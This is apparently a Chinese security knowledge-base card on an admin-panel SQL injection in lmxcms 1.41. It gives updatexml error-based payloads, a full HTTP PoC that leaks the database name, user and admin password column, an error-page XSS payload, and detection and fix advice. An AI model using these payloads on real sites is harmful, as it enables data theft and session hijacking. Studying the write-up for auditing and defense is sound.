---
id: web-generic-sqli-lmxcms-acquisi-insert-value-error-injection
title: lmxcms 后台采集节点 name/content 值拼接 INSERT：updatexml 报错注入回显库名/用户，报错页还可转 XSS
type: scenario
domain: web
path: web/generic/sqli
technique: lmxcms-acquisi-insert-value-error-injection
tags:
- sqli
- php
- mysql
- insert
- error-based
- updatexml
- cms
- lmxcms
- code-audit
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V868
  verified_at: '2026-11-16T18:11:11+08:00'
  notes: '已对照原文与全部47图核对：admin.php?m=Acquisi&a=add 的 AcquisiAction::add 用 d(fieldCj,p(1),array(''mid''))，p(1) 仅 trim 无 addslashes/过滤，d() 仅 mid 强转 int；AcquisiModel::add→Model::addModel→db::addDB 以 $value[]="''$v''" 拼接 INSERT，图16/17 抓包与 Seay 监控语句一致；payload 1'' and updatexml(0,concat(0x7e,database()),1) and '' 回显 sql语句有误XPATH syntax error: ''~test''（图11/16），节点名字 user() 回显 ''~root@localhost''（图12/13）；报错页 XSS '')<img src=1 onerror=alert(1)>'' 与图43-47一致。与前台留言键名注入卡 web-generic-sqli-lmxcms-insert-column-key-values-injection 为同 addDB sink 不同入口/注入位置，保留并列；dedup top 候选均为 related 非同链。原文仅给安装版本 1.41、无受影响区间，未设 affected_versions；未验证点：未本机复跑，原文未给修复版本。'
url: /docs/web/generic/sqli/web-generic-sqli-lmxcms-acquisi-insert-value-error-injection/
draft: false
kb_aliases:
- lmxcms 采集管理注入
- Acquisi add 注入
- lmx_cj 报错注入
- INSERT 值位置 updatexml
- d() p() addDB
- 梦想CMS 后台注入
---

## 一句话结论

lmxcms 后台「采集管理 → 创建节点」接口 `admin.php?m=Acquisi&a=add` 把 POST 的 `name`/`content`（节点名字/备注）经 `p(1)` 仅做 `trim`、`d()` 只挑选字段（`mid` 强转 int），随后 `addDB()` 用 `'$v'` 直接把值拼进 `INSERT INTO lmx_cj(name,mid,content) VALUES(...)`；提交 `1' and updatexml(0,concat(0x7e,database()),1) and '` 即可让 MySQL 在 INSERT 时触发 XPATH 报错，`query()` 又把 `mysql_error()` 原样输出到页面（`sql语句有误XPATH syntax error: '~test'`），形成值位置的报错注入，`user()`、`version()`、子查询均可回显；同一报错页未做 HTML 编码，还能把注入点变成 XSS。

## 原理

- **数据流**：`AcquisiAction::add()` 中 `$data = d($this->fieldCj, p(1), array('mid'))`。`p(1)` 以 `$_POST` 为数据源，默认 `$pe=false`、`$sql=false`、`$mysql=false`，因此对每个值只执行 `trim()`，没有 `addslashes`/关键字过滤；`d()` 按 `fieldCj = ('name','mid','content')` 取字段，仅对 `mid` 做 `(int)` 强转，`name`/`content` 原样返回。
- **危险汇聚点**：`AcquisiModel::add()` → `Model::addModel()` → `db::addDB($tab,$data)`。`addDB` 遍历数据，`$field[]=$key; $value[]="'$v'"`，再 `implode` 成 `INSERT INTO lmx_cj(name,mid,content) VALUES('$name','$mid','$content')`；值两侧的单引号由代码补，但值内部的单引号完全不转义，等价于值位置的字符串拼接注入。
- **为什么 INSERT 也能报错注入**：MySQL 在求值 VALUES 表达式时就会执行函数，`updatexml(0,concat(0x7e,database()),1)` 因第二个参数不是合法 XPath 而抛出 `XPATH syntax error`，错误信息里带有 `concat` 的结果（如 `~test`）；`query()` 中 `$query=mysql_query($sql); if(!$query){ exit('sql语句有误'.mysql_error()); }` 把错误直接输出，攻击者据此读库名、用户名、版本或子查询结果。
- **payload 的闭合结构**：原始 SQL 形如 `... VALUES('1' and updatexml(...) and '')`——payload `1' and updatexml(...) and '` 先用 `1'` 闭合开引号进入表达式，末尾的 `and '` 与代码补的闭引号组成空字符串，使语句语法保持完整，同时确保 `updatexml` 被求值。
- **XSS 彩蛋**：`query()` 的 `exit('sql语句有误'.mysql_error())` 没有 `htmlspecialchars`，错误信息中会带出攻击者输入；把值换成 `')<img src=1 onerror=alert(1)>'` 一类闭合括号/引号的 payload 让报错片段包含标签，响应按 HTML 解析即弹窗；同一 `name`/`content` 字段入库后若在列表页原样输出，还存在存储型 XSS。
- **入口门槛**：该接口在后台，需要管理员会话（原文用安装时设置的 admin/admin 登录）；但一旦进入后台，注入无需额外权限，且后台弱口令/默认口令是常见入口。

## 触发条件

- lmxcms（原文审计版本 1.41）后台可访问且已登录管理员；`AcquisiAction` 的 add 接口存在。
- MySQL 版本支持 `updatexml`（5.1 及以上；PHP 5.x 常见组合），且页面显示数据库错误（`display_errors` 开启或代码主动 `exit(mysql_error())`）。
- `name`/`content` 字段长度限制允许放入 payload（后台表单默认足够）。
- 若错误回显被关闭，可退化为布尔/时间盲注或存储型 XSS。

## 利用步骤

1. 用管理员账号登录 `admin.php?m=Login`，进入「采集管理」。
2. 点击「创建节点」，在「节点名字」或「备注」中填入 payload：
   `1' and updatexml(0,concat(0x7e,database()),1) and '`
3. 点击提交，观察响应是否出现 `sql语句有误XPATH syntax error: '~<库名>'`；节点名字与备注两个参数均可触发（`name`/`content` 都进入 INSERT）。
4. 替换 `database()` 为 `user()`/`version()`/`@@version_comment` 等确认权限与版本；用子查询读管理员表：
   `1' and updatexml(0,concat(0x7e,(select user_ps from lmx_admin limit 1)),1) and '`
5. 若需要更多数据，可把结果分段 `substr` 拼接，或用布尔/时间盲注替代（错误回显被关时）。
6. XSS 验证：在字段中提交 `')<img src=1 onerror=alert(1)>'`，让报错信息包含标签并观察弹窗；替换为读取 Cookie 的脚本可测试后台会话风险。

## PoC

```http
POST /admin.php?m=Acquisi&a=add HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
Content-Type: application/x-www-form-urlencoded
Content-Length: 212

name=1111111111111111111111&mid=1&content=1%27+and+updatexml%280%2Cconcat%280x7e%2Cdatabase%28%29%29%2C1%29+and+%27&backurl=http%3A%2F%2Ftarget%2Fadmin.php%3Fm%3DAcquisi%26a%3Dindex&add=%E6%8F%90%E4%BA%A4
```

```text
# 响应
sql语句有误XPATH syntax error: '~test'
```

```text
# 读取当前用户
节点名字: 1' and updatexml(0,concat(0x7e,user()),1) and '
# 响应: sql语句有误XPATH syntax error: '~root@localhost'
```

```http
# 报错页 XSS（用括号闭合让报错片段包含标签）
content=')<img src=1 onerror=alert(1)>'
```

## 变体与关联

- **同 CMS 另一条注入**：[[web-generic-sqli-lmxcms-insert-column-key-values-injection]] 也是 `addDB` 的 sink，但走前台留言、注入点在 POST 键名（列名位置）；本卡是后台采集节点、注入点在值位置（`name`/`content`），触发条件与 PoC 不同。
- **同 sink 通用模式**：[[web-generic-sqli-insert-visible-field-function-readback]]（INSERT 函数结果落库再回读）、[[web-generic-sqli-xhcms-multi-point-updatexml-error-injection]]（updatexml 报错回显的审计范式）。
- **XSS 关联**：[[web-generic-xss-sql-error-message-query-reflection]]（SQL 报错页原样回显查询语句导致的反射型 XSS，本卡的报错页是同一形态）。
- **变体**：`updatexml` 可换 `extractvalue`；错误回显关闭时用 `and (select ...)` 布尔/时间盲注；`name`/`content` 入库后可在后台列表触发存储型 XSS。
- **边界**：后台口令强且无其他入口、参数被 `addslashes` 或白名单处理、错误信息不回显、`updatexml` 被禁用（MySQL 8 仍可用但需权限）时，报错注入降级。

## 检测与防御

- **修复**：写库统一使用参数化查询/预处理；`addDB` 中值必须经过 `mysqli_real_escape_string`/PDO 绑定，不能 `"'$v'"` 直接拼接；`name`/`content` 做长度与字符白名单。
- **错误处理**：不要把 `mysql_error()` 输出到页面；统一错误页、关闭 `display_errors`，错误只写服务端日志。
- **输出编码**：后台列表/错误页对用户数据做 `htmlspecialchars`，防止报错注入点变成 XSS；会话 Cookie 加 HttpOnly。
- **检测**：请求体出现 `updatexml(`、`extractvalue(`、`concat(0x7e`、`and '` 等特征；后台采集接口短时间多次提交相似 payload；MySQL 错误日志/页面响应出现 `XPATH syntax error`；数据库账号最小权限，禁止读管理员表以外的库。
- **访问控制**：后台使用强口令与 MFA/IP 白名单，降低弱口令进入后台后利用该注入的概率。
